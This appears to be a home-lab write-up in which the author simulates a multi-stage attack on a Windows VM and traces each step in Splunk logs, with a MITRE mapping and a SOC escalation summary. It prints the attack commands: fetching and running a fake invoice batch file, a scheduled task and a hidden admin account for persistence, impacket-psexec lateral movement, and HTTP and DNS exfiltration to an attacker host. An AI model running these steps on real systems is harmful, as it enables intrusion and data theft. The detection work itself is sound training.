# Multi-Stage APT Attack Simulation & Detection (Splunk Lab)

Hi! In this home lab project, I simulated a basic multi-stage attack inside Oracle VirtualBox and practiced detecting every step using **Splunk Enterprise** and Windows Security/System logs.

All steps were done safely on an isolated Host-Only network (`192.168.56.0/24`) using harmless test commands—no real malware was used. Passwords shown in the lab screenshots are throwaway lab values.

---

## Lab Setup

| Machine | OS | Host-Only IP | What it does |
| :--- | :--- | :--- | :--- |
| Attacker | Kali Linux | `192.168.56.103` | Hosts test file, runs `impacket-psexec`, receives HTTP logs |
| Victim | Windows 10 (`DESKTOP-V9F665T`) | `192.168.56.102` | Sends Windows logs to Splunk via Universal Forwarder |
| SIEM | Ubuntu Server | `192.168.56.101` | Runs Splunk Enterprise (index: `windows`) |

*(All VMs use Adapter 1 as NAT for setup/updates and Adapter 2 as Host-Only for the lab network.)*

![Lab Environment](screenshots/01-Lab-Environment-Overview_2.jpg)


---

## Step 1: Attack Simulation (What I Did)

### 1. Creating and Downloading a Test File
On Kali Linux, I created a simple batch file (`Invoice_Dec2026.bat`) that runs `whoami /all` and hosted it using Python on port `8000`:

```bash
mkdir -p ~/apt_task3 && cd ~/apt_task3
echo '@echo off' > Invoice_Dec2026.bat
echo 'whoami /all > C:\Users\Public\recon.txt' >> Invoice_Dec2026.bat
python3 -m http.server 8000
```

![Kali Hosting File](screenshots/02-Kali-Payload-Hosting.png)

On Windows 10, I downloaded and ran it using PowerShell:

```powershell
Invoke-WebRequest -Uri "[http://192.168.56.103:8000/Invoice_Dec2026.bat](http://192.168.56.103:8000/Invoice_Dec2026.bat)" -OutFile "$env:USERPROFILE\Downloads\Invoice_Dec2026.bat"
Start-Process "$env:USERPROFILE\Downloads\Invoice_Dec2026.bat"
Get-Content C:\Users\Public\recon.txt | Select-Object -First 8
```

![Windows Download](screenshots/03-Windows-Payload-Download.png)

### 2. Persistence & New Admin Account
To simulate an attacker staying inside the machine, I checked user privileges (`whoami /all`), created a scheduled task named `WindowsUpdateCheck`, and added a new local user `sysadmin_backup` to the `Administrators` group:

```cmd
schtasks /create /tn "WindowsUpdateCheck" /tr "cmd.exe /c whoami" /sc onlogon /ru System
net user sysadmin_backup <password> /add
net localgroup Administrators sysadmin_backup /add
```

![Recon and Scheduled Task](screenshots/04-Windows-Recon-And-Scheduled-Task.png)

![Admin Account Created](screenshots/05-PrivEsc-Account-And-Admin-Group.png)

### 3. Lateral Movement with `impacket-psexec`
From Kali Linux, I used the new `sysadmin_backup` account to run `hostname` remotely on the Windows VM. Impacket connected to `ADMIN$`, uploaded `LoslxCGp.exe`, created a temporary service called `KHLY`, ran the command, and cleaned it up.

```bash
impacket-psexec sysadmin_backup:<password>@192.168.56.102 "hostname"
```

![Impacket PsExec](screenshots/06-Lateral-Movement-Impacket-PsExec.jpg)

### 4. Simulated Data Exfiltration
I tried a fake DNS lookup (`nslookup.exe`) and then sent basic host info (`DESKTOP-V9F665T`, user `sysadmin_backup`) to a Python HTTP server running on Kali port `8080`:

```powershell
Invoke-WebRequest -Uri "[http://192.168.56.103:8080/?host=$env:COMPUTERNAME&user=sysadmin_backup&status=Exfiltrated](http://192.168.56.103:8080/?host=$env:COMPUTERNAME&user=sysadmin_backup&status=Exfiltrated)"
```

The first request to `/exfil` returned `404`, and the request to `/` succeeded with `200 OK` at `14:17:40 IST` (`08:47:40 GMT`).

![Kali HTTP Logs](screenshots/07-Exfil-Kali-HTTP-Server-Logs.jpg)

![Windows 200 OK](screenshots/08-Exfil-Windows-HTTP-200.png)

---

## Step 2: Detection in Splunk (What I Found)

### Batch File Execution — Event ID `4688`
Windows logged `cmd.exe` running `Invoice_Dec2026.bat` from `C:\Users\vivek\Downloads\` at `01:13:53 PM`.

![Splunk 4688 Batch](screenshots/09-Splunk-4688-Batch-Execution.png)

### Encoded PowerShell — Event ID `4688`
Caught `powershell.exe -EncodedCommand dwBoAG8AYQBtAGkAIAAvAGEAbABsAA==` at `01:34:14 PM`. When decoded (Base64 UTF-16LE), it turns out to be `whoami /all`.

![Splunk 4688 Encoded PS](screenshots/10-Splunk-4688-Encoded-PowerShell.png)

### Scheduled Task Command — Event ID `4688`
Caught `schtasks /create /tn "WindowsUpdateCheck" /tr "cmd.exe /c whoami" /sc onlogon /ru System` at `01:34:15 PM`.

![Splunk 4688 Schtasks](screenshots/11-Splunk-4688-Scheduled-Task.png)

### New Local Account — Event ID `4720`
Showed user `vivek` creating `sysadmin_backup` (SID ending in `-1006`) at `01:34:18 PM`.

![Splunk 4720](screenshots/12-Splunk-4720-Account-Created.png)

### Local Group Change — Event ID `4732`
Using `index=windows (EventCode=4720 OR EventCode=4732)`, I saw member-added events at `01:34:18 PM` and `01:44:50 PM`. *(In this screenshot, the group name field is scrolled down below the view, so I matched it with the admin command and later elevated logon.)*

![Splunk 4732](screenshots/13-Splunk-4732-Group-Membership.png)

### Remote Network Logon — Event ID `4624`
At `01:50:46 PM`, `sysadmin_backup` logged in with **Logon Type `3`** (Network), **Elevated Token: Yes**, from Kali IP `192.168.56.103`.

![Splunk 4624](screenshots/14-Splunk-4624-Network-Logon-PsExec.png)

### PsExec Service Installed — Event ID `7045`
Two seconds later (`01:50:48 PM`), a new service **`KHLY`** (`%systemroot%\LoslxCGp.exe`) was installed using the same SID ending in `-1006` (`sysadmin_backup`).

![Splunk 7045](screenshots/15-Splunk-7045-KHLY-Service.png)

### DNS Exfiltration Attempt — Event ID `4688`
Caught `nslookup.exe confidential-finance-dump.evil-c2-server.com 192.168.56.103` at `02:06:56 PM` (and repeated at `02:09:39 PM`).

![Splunk 4688 DNS](screenshots/16-Splunk-4688-DNS-Exfil-Attempt.png)

---

## Combined Splunk Query & Timeline

I put all the main events into one Splunk search to see the full attack order in a single table (**14 events** from `13:13:53` to `14:09:39`):

```spl
index=windows ((EventCode=4688 (Process_Command_Line="*EncodedCommand*" OR Process_Command_Line="*Invoice_Dec2026*" OR Process_Command_Line="*schtasks*" OR Process_Command_Line="*192.168.56.103*")) OR EventCode=4720 OR EventCode=4732 OR EventCode=7045 OR (EventCode=4624 Logon_Type=3))
| table _time EventCode Account_Name Process_Command_Line Service_Name
| sort _time
```

*(Note: Event `7045` for `KslD` at `13:17:36` was unrelated background Windows activity; the simulated PsExec service is `KHLY` at `13:50:48`.)*

![Combined Timeline](screenshots/17-Splunk-Combined-Attack-Timeline.png)

---

## Simple MITRE ATT&CK Mapping

| Stage | ID | Technique | What happened in my lab |
| :--- | :--- | :--- | :--- |
| File Download | `T1105` | Ingress Tool Transfer | Downloaded `Invoice_Dec2026.bat` from Kali |
| Execution | `T1059.003` | Command Shell | Ran batch file via `cmd.exe` (`4688`) |
| Execution | `T1059.001` | PowerShell | Ran `-EncodedCommand` (`4688`) |
| Discovery | `T1033` | System Owner/User Discovery | Ran `whoami /all` |
| Persistence | `T1053.005` | Scheduled Task | Created `WindowsUpdateCheck` (`4688`) |
| Persistence | `T1136.001` | Create Local Account | Created `sysadmin_backup` (`4720`) |
| Privilege Escalation | `T1098` | Account Manipulation | Added user to `Administrators` (`4732`) |
| Lateral Movement | `T1021.002` | SMB/Admin Shares | `impacket-psexec` via `ADMIN$` (`4624` Type `3`) |
| Remote Execution | `T1569.002` | Service Execution | Installed `KHLY` service (`7045`) |
| Exfiltration | `T1048.003` | Exfiltration Over Unencrypted Protocol | DNS lookup and HTTP GET to Kali |

---

## SOC L1 Incident Summary & Escalation Steps

* **Severity:** High (True Positive — simulated lab incident)
* **Host affected:** `DESKTOP-V9F665T` (`192.168.56.102`)
* **Attacker IP:** `192.168.56.103`
* **Key IOCs:** `Invoice_Dec2026.bat`, `WindowsUpdateCheck` task, `sysadmin_backup` user (SID ending `-1006`), `KHLY` service, `LoslxCGp.exe`, `confidential-finance-dump.evil-c2-server.com`

### Immediate SOC L1 Actions (No Unauthorized Cleanup)
1. **Validate & Correlate:** Confirmed True Positive by linking process creation (`4688`), rogue account creation (`4720`), group change (`4732`), elevated network logon (`4624` Type `3`), and remote service install (`7045`).
2. **Preserve Evidence:** Documented timestamps, RecordNumbers, Logon IDs, user SID (`-1006`), and Splunk query results. Avoided deleting `sysadmin_backup`, the scheduled task, or dropped files so forensic evidence stays intact for L2/IR.
3. **Escalate to SOC L2 / Incident Response:** Created an escalation ticket with affected host details, attacker IP, full timeline, and IOCs for containment approval.

### Recommended Actions for L2 / IR (After Approval & Forensic Collection)
* Network-isolate `DESKTOP-V9F665T` and block `192.168.56.103` at the firewall.
* Disable (and remove only after forensic review) `sysadmin_backup` and audit local `Administrators` membership.
* Reset the password for `vivek`.
* Remove the `WindowsUpdateCheck` scheduled task and verify `KHLY` / `LoslxCGp.exe` are completely gone.

---

## What I Learned

* Checking **Event ID `4698`** returned `0` events because scheduled task auditing was off—so turning on `4688` command-line logging helped me still catch `schtasks.exe`.
* Matching the **user SID** (`-1006`) connected account creation (`4720`), network logon (`4624`), and remote service install (`7045`) into one clear story.
* Next, I want to add **Sysmon** and **PowerShell Script Block Logging (`4104`)** to catch more details on network and script activity.

